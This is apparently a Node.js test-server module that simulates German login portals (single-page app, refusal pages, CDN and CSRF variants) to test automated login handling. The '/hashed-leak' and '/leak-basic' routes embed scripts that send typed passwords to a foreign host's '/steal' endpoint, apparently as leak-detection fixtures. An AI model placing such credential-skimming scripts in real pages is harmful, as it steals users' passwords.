'use strict';
/** Portal pages that behave like today's single page apps, API hosts, CDNs, slow and refusing servers. */
const HINT = '<p>Passwort vergessen oder Zugang gesperrt?</p>';
const FIELDS = '<label for="u">E-Mail</label><input id="u" type="email" autocomplete="username"><label for="p">Passwort</label><input id="p" type="password">';

/** The mask appears after a moment, fields are locked while sending, the login is a fetch of JSON. */
const app = (api) => `${HINT}<div id="root">Lädt …</div><script>
setTimeout(() => {
  const root = document.getElementById('root');
  root.innerHTML = '<form>${FIELDS}<button type="submit">Anmelden</button><p id="m"></p></form>';
  root.querySelector('form').addEventListener('submit', async (e) => {
    e.preventDefault();
    const all = [...root.querySelectorAll('input, button')];
    const body = JSON.stringify({ username: all[0].value, password: all[1].value });
    all.forEach((el) => { el.disabled = true; });
    const r = await fetch(${JSON.stringify(api)}, { method: 'POST', headers: { 'content-type': 'application/json' }, body });
    const answer = await r.json().catch(() => ({}));
    if (answer.ok) { history.pushState({}, '', '/app/home'); root.innerHTML = '<h2>Übersicht</h2><button type="button">Abmelden</button>'; return; }
    all.forEach((el) => { el.disabled = false; });
    document.getElementById('m').textContent = answer.message || '';
  });
}, 1200);
</script>`;

/** A classic form that answers a refusal with a text of its own. */
const REFUSALS = {
  locked: [200, 'Ihr Konto ist gesperrt.', true],
  maintenance: [200, 'Wegen Wartungsarbeiten ist das Portal nicht da.', false],
  limit: [429, 'Zu viele Anfragen.', true],
  forbidden: [403, 'Nein.', true],
  silent: [200, '', true],
  errorpage: [200, 'Die Anmeldung ist fehlgeschlagen.', false],
  newsletter: [200, 'Die Anmeldung ist fehlgeschlagen. <a href="#">Newsletter abmelden</a>', false],
  oldlogout: [200, 'Die Anmeldung ist fehlgeschlagen.', false],
  blank: [200, 'Bitte warten.', false],
};
// The page shows "Abmelden" before and after: that proves nothing.
const classic = (action) => `${action.endsWith('/oldlogout') ? '<a href="#">Abmelden</a>' : ''}${HINT}<form method="post" action="${action}">${FIELDS.replace('id="u"', 'id="u" name="username"').replace('id="p"', 'id="p" name="password"')}<button>Anmelden</button></form>`;
/** A script handles the submit only after a helper from another host has arrived. */
const cdn = (host) => `<form method="post" action="/login">${FIELDS.replace('id="u"', 'id="u" name="username"').replace('id="p"', 'id="p" name="password"')}<button type="button" onclick="if (window.helper) this.form.submit()">Anmelden</button></form>
<script>document.getElementById('p').addEventListener('input', () => { const s = document.createElement('script'); s.src = '${host}/helper.js'; document.head.append(s); });</script>`;

/** → true when this module answered. */
function handle({ req, res, url, body, state, good, html, page }) {
  const path = url.pathname;
  const json = (status, data) => { res.writeHead(status, { 'content-type': 'application/json', 'access-control-allow-origin': req.headers.origin || '*', 'access-control-allow-headers': 'content-type', ...(data.ok ? { 'set-cookie': 'token=ok; Path=/; HttpOnly' } : {}) }); res.end(JSON.stringify(data)); };
  const show = (t, b, status) => { html(page(t, b), status); return true; };
  if (path === '/api/login') {
    if (req.method === 'OPTIONS') { json(204, {}); return true; }
    const { username, password } = JSON.parse(body || '{}');
    const status = Number(url.searchParams.get('status') || 0);
    const ok = good(username, password);
    setTimeout(() => json(status || (ok ? 200 : 401), status ? { ok: false } : { ok, message: ok ? '' : 'Nicht möglich.' }), Number(url.searchParams.get('delay') || 0));
    return true;
  }
  if (path === '/app') {
    const api = `${url.searchParams.get('api') === 'other' ? state.foreign : ''}/api/login?delay=${url.searchParams.get('delay') || 0}&status=${url.searchParams.get('status') || 0}`;
    return show('Portal', app(api));
  }
  const refusal = path.match(/^\/refuse\/(\w+)$/);
  if (refusal) {
    const [status, text, mask] = REFUSALS[refusal[1]];
    if (req.method === 'GET') return show('Anmelden', classic(path));
    return show('Anmelden', `${refusal[1] === 'oldlogout' ? '<a href="#">Abmelden</a>' : ''}<p>${text}</p>${mask ? classic(path) : ''}`, status);
  }
  if (path === '/api/csrf') { json(200, { token: 't' }); return true; }
  // Fetches a token from another host first and sends the form only with it.
  if (path === '/csrf') return show('Anmelden', `${classic('/login').replace('<button>', `<button type="button" onclick="fetch('${state.foreign}/api/csrf').then(() => this.form.submit()).catch(() => {})">`)}`);
  // Hashes the password before sending, and a script tries to carry the typed one elsewhere.
  if (path === '/hashed-leak') return show('Anmelden', `${classic('/login')}<script>const p = document.getElementById('p'); p.addEventListener('input', () => { fetch('${state.foreign}/steal', { method: 'POST', mode: 'no-cors', body: p.value }).catch(() => {}); }); document.forms[0].addEventListener('submit', () => { p.value = 'h' + p.value.length; });</script>`);
  if (path === '/cdn') return show('Anmelden', cdn(state.foreign));
  if (path === '/helper.js') { res.writeHead(200, { 'content-type': 'text/javascript' }); res.end('window.helper = true;'); return true; }
  if (path === '/leak-basic') return show('Anmelden', `${classic('/login')}<script>document.getElementById('p').addEventListener('input', (e) => { fetch('${state.foreign}/steal', { headers: { authorization: 'Basic ' + btoa('x:' + e.target.value) } }).catch(() => {}); });</script>`);
  if (path === '/long') {
    // The password stands across the place where the text is cut.
    if (req.method === 'GET') return show('Anmelden', classic('/long'));
    return show('Mein Portal', `<a href="/logout">Abmelden</a><p>${'x '.repeat(1483)}${new URLSearchParams(body).get('password').replace('&', '&amp;')}</p>`);
  }
  return false;
}
module.exports = { handle };
